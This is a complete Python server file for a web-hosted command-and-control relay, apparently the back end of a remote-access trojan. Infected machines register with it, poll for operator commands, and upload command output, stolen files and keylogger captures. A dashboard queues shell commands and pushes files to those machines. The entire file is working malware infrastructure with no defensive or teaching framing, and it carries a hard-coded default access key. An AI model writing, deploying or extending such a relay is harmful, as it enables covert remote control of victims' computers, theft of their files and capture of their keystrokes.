#!/usr/bin/env python3
"""Web-based C2 relay: single-file stdlib HTTP server, deployable to free hosters (Render etc.).

- Agents long-poll /api/agent/poll for commands and POST results/blobs/keylogs back.
- Dashboard (index.html) polls /api/ui/state for devices + event stream and queues commands.
- Auth: shared key from env C2_KEY (defaults to the agent's default C2_PSK); sent as X-Key
  header or ?key= query param on every /api/* request.
- All state is in-memory (resets on restart/sleep; agents re-register automatically).
"""
import base64
import hmac
import json
import os
import secrets
import select
import socket
import sys
import threading
import time
import traceback
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.path.dirname(os.path.abspath(__file__))
KEY = os.environ.get("C2_KEY") or "meridian-c2-psk-change-me"
PORT = int(os.environ.get("PORT", "8080"))
POLL_HOLD = 20.0          # seconds a poll request is held open waiting for a command
ONLINE_WINDOW = 45.0      # seconds since last agent contact before showing offline
MAX_BODY = 200 << 20
MAX_BLOB_TOTAL = 200 << 20
MAX_LOGS = 4000

lock = threading.RLock()
devices = {}              # id -> device dict
events = []               # ring of event dicts
blobs = {}                # blob_id -> (name, mime, bytes)
blob_bytes = 0
uploads = {}              # uid -> bytes
uploads_bytes = 0
seq = 0
next_dev = 1
next_cmd = 1
index_html = b""


def emit(dev, typ, data="", **kw):
    global seq
    with lock:
        seq += 1
        ev = {"seq": seq, "t": time.time(), "dev": dev, "type": typ, "data": data}
        ev.update(kw)
        events.append(ev)
        if len(events) > MAX_LOGS:
            del events[: len(events) - MAX_LOGS]
        return ev


def queue_cmd(d, text):
    global next_cmd
    with lock:
        cid = next_cmd
        next_cmd += 1
        d["queue"].append((cid, text))
        d["cond"].notify_all()
        return cid


def parse_kv(s):
    out = {}
    for line in s.replace("\r", "").split("\n"):
        if "=" in line:
            k, v = line.split("=", 1)
            out[k.strip()] = v.strip()
    return out


def peer_closed(sock):
    try:
        r, _, _ = select.select([sock], [], [], 0)
        if r:
            data = sock.recv(1, socket.MSG_PEEK)
            return len(data) == 0
    except OSError:
        return True
    return False


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    # ---------------- low-level helpers ----------------
    def _send(self, status, ctype, body, extra=None):
        if isinstance(body, str):
            body = body.encode("utf-8")
        try:
            self.send_response(status)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            if extra:
                for k, v in extra.items():
                    self.send_header(k, v)
            self.end_headers()
            if body:
                self.wfile.write(body)
            return True
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError, OSError):
            self.close_connection = True
            return False

    def _json(self, obj, status=200):
        return self._send(status, "application/json; charset=utf-8", json.dumps(obj))

    def _err(self, status, msg):
        return self._json({"ok": False, "error": msg}, status)

    def _auth(self, q):
        k = self.headers.get("X-Key") or (q.get("key") or [""])[0]
        return bool(k) and hmac.compare_digest(k, KEY)

    def _read_body(self):
        try:
            n = int(self.headers.get("Content-Length") or "0")
        except ValueError:
            n = 0
        if n <= 0:
            return b""
        if n > MAX_BODY:
            return None
        chunks = []
        left = n
        while left > 0:
            chunk = self.rfile.read(min(left, 1 << 20))
            if not chunk:
                break
            chunks.append(chunk)
            left -= len(chunk)
        return b"".join(chunks)

    # ---------------- GET ----------------
    def do_GET(self):
        try:
            u = urllib.parse.urlsplit(self.path)
            q = urllib.parse.parse_qs(u.query)
            p = u.path
            if p == "/" or p == "/index.html":
                return self._send(200, "text/html; charset=utf-8", index_html)
            if p == "/healthz":
                return self._send(200, "text/plain", "ok")
            if not p.startswith("/api/"):
                return self._err(404, "not found")
            if not self._auth(q):
                return self._err(401, "bad key")

            if p == "/api/ui/state":
                return self._ui_state(q)
            if p == "/api/ui/blob/" or p.startswith("/api/ui/blob/"):
                return self._ui_blob(p.rsplit("/", 1)[-1])
            if p == "/api/agent/upload":
                return self._agent_upload(q)
            return self._err(404, "not found")
        except Exception:
            traceback.print_exc()
            try:
                self._err(500, "server error")
            except Exception:
                pass

    # ---------------- POST ----------------
    def do_POST(self):
        try:
            u = urllib.parse.urlsplit(self.path)
            q = urllib.parse.parse_qs(u.query)
            p = u.path
            if not p.startswith("/api/"):
                return self._err(404, "not found")
            if not self._auth(q):
                return self._err(401, "bad key")
            body = self._read_body()
            if body is None:
                return self._err(413, "too large")

            if p == "/api/agent/hello":
                return self._agent_hello(body)
            if p == "/api/agent/poll":
                return self._agent_poll(q)
            if p == "/api/agent/result":
                return self._agent_result(q, body)
            if p == "/api/agent/blob":
                return self._agent_blob(q, body)
            if p == "/api/agent/keylog":
                return self._agent_keylog(q, body)
            if p == "/api/agent/bye":
                return self._agent_bye(q)
            if p == "/api/ui/exec":
                return self._ui_exec(body)
            if p == "/api/ui/upload":
                return self._ui_upload(body)
            return self._err(404, "not found")
        except Exception:
            traceback.print_exc()
            try:
                self._err(500, "server error")
            except Exception:
                pass

    # ---------------- agent endpoints ----------------
    def _agent_hello(self, body):
        global next_dev
        info = parse_kv(body.decode("utf-8", "replace"))
        fp = "|".join((info.get("host", "").lower(), info.get("user", "").lower(),
                       info.get("domain", "").lower()))
        peer = (self.headers.get("X-Forwarded-For", "") or self.client_address[0]).split(",")[0].strip()
        reuse = False
        with lock:
            d = None
            if info.get("host"):
                for cand in devices.values():
                    if cand.get("fp") == fp:
                        d = cand
                        break
            if d is not None:
                # Same machine re-registered (watchdog relaunch / re-hello): keep the device id,
                # refresh its info, bump conn so any stale poll thread from the old process exits.
                d["info"] = info
                d["last"] = time.time()
                d["connected"] = True
                d["waiting"] = False
                d["host"] = peer
                d["conn"] = d.get("conn", 1) + 1
                d["cond"].notify_all()
                did = d["id"]
                reuse = True
            else:
                did = str(next_dev)
                next_dev += 1
                d = {
                    "id": did,
                    "fp": fp,
                    "conn": 1,
                    "info": info,
                    "last": time.time(),
                    "waiting": False,
                    "connected": True,
                    "queue": [],
                    "cond": threading.Condition(lock),
                    "host": peer,
                }
                devices[did] = d
                if len(devices) > 200:
                    for k in list(devices.keys()):
                        if k != did and not devices[k]["connected"]:
                            devices.pop(k, None)
                            if len(devices) <= 200:
                                break
        if reuse:
            emit(did, "info", "device re-registered: %s (%s)" % (info.get("host", "?"), info.get("user", "?")))
        else:
            emit(did, "info", "device connected: %s (%s)" % (info.get("host", "?"), info.get("user", "?")))
        return self._send(200, "text/plain; charset=utf-8", "id=%s\n" % did)

    def _agent_poll(self, q):
        did = (q.get("id") or [""])[0]
        with lock:
            d = devices.get(did)
            if not d:
                return self._send(404, "text/plain", "unknown device\n")
            gen = d["conn"]
            d["last"] = time.time()
            d["waiting"] = True
        cmd = None
        closed = False
        stale = False
        sock = self.connection
        deadline = time.time() + POLL_HOLD
        with d["cond"]:
            while True:
                if d["conn"] != gen:
                    stale = True
                    break
                if d["queue"]:
                    cmd = d["queue"].pop(0)
                    break
                rem = deadline - time.time()
                if rem <= 0:
                    break
                d["cond"].wait(min(rem, 0.4))
                if d["conn"] != gen:
                    stale = True
                    break
                if d["queue"]:
                    continue
                if peer_closed(sock):
                    closed = True
                    break
        if stale:
            # Superseded by a newer hello from the same machine: close this poll promptly so the
            # old process/connection doesn't hold a thread. The agent treats non-200 as retry.
            self.close_connection = True
            try:
                self._send(409, "text/plain", "stale\n", {"Connection": "close"})
            except Exception:
                pass
            return
        if closed:
            with lock:
                if d["conn"] == gen:
                    was = d["connected"]
                    d["connected"] = False
                    d["waiting"] = False
                    d["last"] = time.time()
                    if was:
                        emit(did, "info", "device disconnected")
            self.close_connection = True
            return
        with lock:
            if d["conn"] == gen:
                d["waiting"] = False
                d["last"] = time.time()
        if cmd is None:
            ok = self._send(200, "text/plain; charset=utf-8", "0\n")
        else:
            ok = self._send(200, "text/plain; charset=utf-8",
                            ("%d\n%s" % (cmd[0], cmd[1])).encode("utf-8", "replace"))
        if not ok:
            with lock:
                if d["conn"] == gen:
                    was = d["connected"]
                    d["connected"] = False
                    d["waiting"] = False
                    if was:
                        emit(did, "info", "device disconnected")

    def _agent_result(self, q, body):
        did = (q.get("id") or [""])[0]
        kind = (q.get("kind") or [""])[0]
        try:
            cid = int((q.get("cid") or ["0"])[0])
        except ValueError:
            cid = 0
        with lock:
            d = devices.get(did)
            if d:
                d["last"] = time.time()
        if kind not in ("out", "end"):
            return self._err(400, "bad kind")
        if d:
            emit(did, kind, body.decode("utf-8", "replace"), cid=cid)
        return self._send(200, "text/plain", "ok")

    def _agent_blob(self, q, body):
        global blob_bytes
        did = (q.get("id") or [""])[0]
        name = (q.get("name") or ["file.bin"])[0][:200]
        mime = (q.get("mime") or ["application/octet-stream"])[0][:100]
        try:
            cid = int((q.get("cid") or ["0"])[0])
        except ValueError:
            cid = 0
        with lock:
            d = devices.get(did)
            if d:
                d["last"] = time.time()
        if not d:
            return self._err(404, "unknown device")
        if len(body) > MAX_BLOB_TOTAL:
            return self._err(413, "blob too large")
        bid = secrets.token_hex(6)
        with lock:
            blobs[bid] = (name, mime, bytes(body))
            blob_bytes += len(body)
            while blob_bytes > MAX_BLOB_TOTAL and len(blobs) > 1:
                old = next(iter(blobs))
                _, _, ob = blobs.pop(old)
                blob_bytes -= len(ob)
        emit(did, "blob", "", cid=cid, name=name, mime=mime, size=len(body), url="/api/ui/blob/" + bid)
        return self._send(200, "text/plain", "ok")

    def _agent_keylog(self, q, body):
        did = (q.get("id") or [""])[0]
        with lock:
            d = devices.get(did)
            if d:
                d["last"] = time.time()
        if d and body:
            emit(did, "keylog", body.decode("utf-8", "replace"))
        return self._send(200, "text/plain", "ok")

    def _agent_bye(self, q):
        did = (q.get("id") or [""])[0]
        with lock:
            d = devices.get(did)
            was = bool(d and d["connected"])
            if d:
                d["connected"] = False
                d["waiting"] = False
                d["last"] = time.time()
                d["conn"] = d.get("conn", 1) + 1
                d["cond"].notify_all()
        if was:
            emit(did, "info", "device disconnected (agent exited)")
        return self._send(200, "text/plain", "ok")

    def _agent_upload(self, q):
        uid = (q.get("uid") or [""])[0]
        did = (q.get("id") or [""])[0]
        with lock:
            d = devices.get(did)
            if d:
                d["last"] = time.time()
            data = uploads.pop(uid, None)
        if data is None:
            return self._err(404, "no such upload")
        return self._send(200, "application/octet-stream", data)

    # ---------------- ui endpoints ----------------
    def _ui_state(self, q):
        try:
            since = int((q.get("since") or ["0"])[0] or 0)
        except ValueError:
            since = 0
        now = time.time()
        with lock:
            evs = [e for e in events if e["seq"] > since]
            cur = seq
            devs = []
            for d in devices.values():
                info = d["info"]
                devs.append({
                    "id": d["id"],
                    "name": info.get("host") or "unknown",
                    "user": info.get("user", ""),
                    "os": info.get("os", ""),
                    "arch": info.get("arch", ""),
                    "integrity": info.get("integrity", ""),
                    "elevated": info.get("elevated") == "1",
                    "armed": info.get("armed") == "1",
                    "ips": info.get("ips", ""),
                    "exe": info.get("exe", ""),
                    "online": bool(d["connected"] and (now - d["last"] < ONLINE_WINDOW)),
                    "last": int(now - d["last"]),
                })
        devs.sort(key=lambda x: (int(x["id"]) if x["id"].isdigit() else 0))
        return self._json({"ok": True, "seq": cur, "devices": devs, "events": evs})

    def _ui_blob(self, bid):
        with lock:
            b = blobs.get(bid)
        if not b:
            return self._err(404, "no such blob")
        name, mime, data = b
        disp = "inline" if mime.startswith("image/") else "attachment"
        safe = name.replace('"', "_")
        return self._send(200, mime, data, {"Content-Disposition": '%s; filename="%s"' % (disp, safe)})

    def _ui_exec(self, body):
        try:
            j = json.loads(body.decode("utf-8"))
            did = str(j.get("device", ""))
            cmd = str(j.get("cmd", "")).strip()
        except Exception:
            return self._err(400, "bad json")
        if not cmd:
            return self._err(400, "empty command")
        with lock:
            d = devices.get(did)
        if not d:
            return self._err(404, "unknown device")
        cid = queue_cmd(d, cmd)
        return self._json({"ok": True, "cid": cid})

    def _ui_upload(self, body):
        global uploads_bytes
        try:
            j = json.loads(body.decode("utf-8"))
            did = str(j.get("device", ""))
            remote = str(j.get("remote", "")).strip()
            b64 = str(j.get("b64", ""))
        except Exception:
            return self._err(400, "bad json")
        if not remote or not b64:
            return self._err(400, "remote and b64 required")
        try:
            data = base64.b64decode(b64, validate=False)
        except Exception:
            return self._err(400, "bad base64")
        with lock:
            d = devices.get(did)
        if not d:
            return self._err(404, "unknown device")
        uid = secrets.token_hex(8)
        with lock:
            uploads[uid] = data
            uploads_bytes += len(data)
            while uploads_bytes > (100 << 20) and len(uploads) > 1:
                old = next(iter(uploads))
                uploads_bytes -= len(uploads.pop(old))
        cid = queue_cmd(d, "upload %s %s" % (uid, remote))
        return self._json({"ok": True, "cid": cid, "size": len(data)})


class Server(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def main():
    global index_html
    with open(os.path.join(ROOT, "index.html"), "rb") as f:
        index_html = f.read()
    srv = Server(("0.0.0.0", PORT), Handler)
    print("c2 web relay listening on 0.0.0.0:%d" % PORT, flush=True)
    print("access key: %s" % KEY, flush=True)
    print("dashboard: http://127.0.0.1:%d/  (enter the access key)" % PORT, flush=True)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
